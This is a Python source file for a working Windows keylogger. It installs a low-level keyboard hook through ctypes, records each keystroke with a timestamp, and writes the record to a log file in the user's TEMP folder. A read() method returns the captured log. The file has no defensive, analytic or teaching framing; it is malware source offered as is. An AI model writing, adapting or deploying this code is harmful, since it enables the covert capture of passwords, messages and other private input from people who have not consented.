# keylogger.py
import ctypes, ctypes.wintypes, time, threading, os

LOG_FILE = os.path.join(os.environ.get("TEMP", "."), "kl.log")

class KeyLogger:
    def __init__(self):
        self.buf = []
        self.running = False
        self._proc = None
        self._hook = None

    def _vk_to_char(self, vk: int, scan: int) -> str:
        try:
            user32 = ctypes.windll.user32
            state = (ctypes.c_ubyte * 256)()
            user32.GetKeyboardState(state)
            buf = ctypes.create_unicode_buffer(8)
            n = user32.ToUnicode(vk, scan, state, buf, 8, 0)
            if n > 0:
                return buf.value
        except Exception:
            pass
        return ""

    def _hook_fn(self):
        user32 = ctypes.windll.user32
        WH_KEYBOARD_LL = 13
        WM_KEYDOWN = 0x0100
        WM_SYSKEYDOWN = 0x0104

        class KBD(ctypes.Structure):
            _fields_ = [("vkCode", ctypes.wintypes.DWORD),
                        ("scanCode", ctypes.wintypes.DWORD),
                        ("flags", ctypes.wintypes.DWORD),
                        ("time", ctypes.wintypes.DWORD),
                        ("dwExtraInfo", ctypes.POINTER(ctypes.c_ulong))]

        def proc(nCode, wParam, lParam):
            if nCode == 0 and wParam in (WM_KEYDOWN, WM_SYSKEYDOWN):
                k = ctypes.cast(lParam, ctypes.POINTER(KBD)).contents
                ch = self._vk_to_char(k.vkCode, k.scanCode)
                ts = time.strftime("%Y-%m-%d %H:%M:%S")
                if ch:
                    self.buf.append(f"[{ts}] {ch}\n")
                elif k.vkCode == 0x0D:
                    self.buf.append(f"[{ts}] [ENTER]\n")
                elif k.vkCode == 0x08:
                    self.buf.append(f"[{ts}] [BKSP]\n")
                elif k.vkCode == 0x09:
                    self.buf.append(f"[{ts}] [TAB]\n")
                elif k.vkCode == 0x1B:
                    self.buf.append(f"[{ts}] [ESC]\n")
                if len(self.buf) > 50:
                    self._flush()
            return user32.CallNextHookEx(None, nCode, wParam, lParam)

        HOOKPROC = ctypes.WINFUNCTYPE(ctypes.c_int, ctypes.c_int,
                                      ctypes.wintypes.WPARAM, ctypes.wintypes.LPARAM)
        self._proc = HOOKPROC(proc)
        self._hook = user32.SetWindowsHookExA(WH_KEYBOARD_LL, self._proc, None, 0)
        msg = ctypes.wintypes.MSG()
        while self.running and user32.GetMessageA(ctypes.byref(msg), None, 0, 0):
            user32.TranslateMessage(ctypes.byref(msg))
            user32.DispatchMessageA(ctypes.byref(msg))
        if self._hook:
            user32.UnhookWindowsHookEx(self._hook)

    def _flush(self):
        try:
            with open(LOG_FILE, "a", encoding="utf-8") as f:
                f.writelines(self.buf)
            self.buf.clear()
        except Exception:
            pass

    def start(self):
        self.running = True
        threading.Thread(target=self._hook_fn, daemon=True).start()

    def stop(self):
        self.running = False
        self._flush()

    def read(self) -> bytes:
        try:
            return open(LOG_FILE, "rb").read()
        except Exception:
            return b""
